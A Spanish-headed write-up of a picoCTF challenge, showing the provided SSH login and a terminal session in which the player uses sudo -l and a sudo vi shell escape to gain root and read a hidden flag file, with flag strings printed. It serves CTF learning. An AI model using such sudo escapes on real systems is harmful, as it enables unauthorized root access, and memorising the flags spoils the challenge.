## Descripción
Can you read files in the root file?

The system admin has provisioned an account for you on the main server:

`ssh -p 50342 [picoplayer@saturn.picoctf.net](mailto:picoplayer@saturn.picoctf.net)`

Password: `UYiOazkqY2`.

Can you login and read the root file?

Instance

Expires in 14:47

Hints

1.- What permissions do you have?
## Solución
```
The authenticity of host '[saturn.picoctf.net]:50342 ([13.59.203.175]:50342)' can't be established.
ED25519 key fingerprint is SHA256:HKm/Bw1C+mhj23vO8tXULrgLFYvzP6gQH2IwgUiQTok.
This host key is known by the following other names/addresses:
    ~/.ssh/known_hosts:11: [hashed name]
    ~/.ssh/known_hosts:13: [hashed name]
Are you sure you want to continue connecting (yes/no/[fingerprint])? yes
Warning: Permanently added '[saturn.picoctf.net]:50342' (ED25519) to the list of known hosts.
picoplayer@saturn.picoctf.net's password: 
Welcome to Ubuntu 20.04.5 LTS (GNU/Linux 6.17.0-1019-aws x86_64)

 * Documentation:  https://help.ubuntu.com
 * Management:     https://landscape.canonical.com
 * Support:        https://ubuntu.com/advantage

This system has been minimized by removing packages and content that are
not required on a system that users do not log into.

To restore this content, you can run the 'unminimize' command.

The programs included with the Ubuntu system are free software;
the exact distribution terms for each program are described in the
individual files in /usr/share/doc/*/copyright.

Ubuntu comes with ABSOLUTELY NO WARRANTY, to the extent permitted by
applicable law.

picoplayer@challenge:~$ sudo -l
[sudo] password for picoplayer: 
Matching Defaults entries for picoplayer on challenge:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin

User picoplayer may run the following commands on challenge:
    (ALL) /usr/bin/vi
picoplayer@challenge:~$ sudo vi

root@challenge:/home/picoplayer# cd /root
root@challenge:~# ls
root@challenge:~# cat flag.txt
cat: flag.txt: No such file or directory
root@challenge:~# cat .flag.txt
picoCTF{uS1ng_v1m_3dit0r_89e9cf1a}
root@challenge:~# Connection to saturn.picoctf.net closed by remote host.
Connection to saturn.picoctf.net closed.


academy{uS1ng_v1m_3dit0r_d0b212e0}
```
```


```

## Notas Adicionales

## Referencias
-- [https://webshell.cylabacademy.org/](https://webshell.cylabacademy.org/)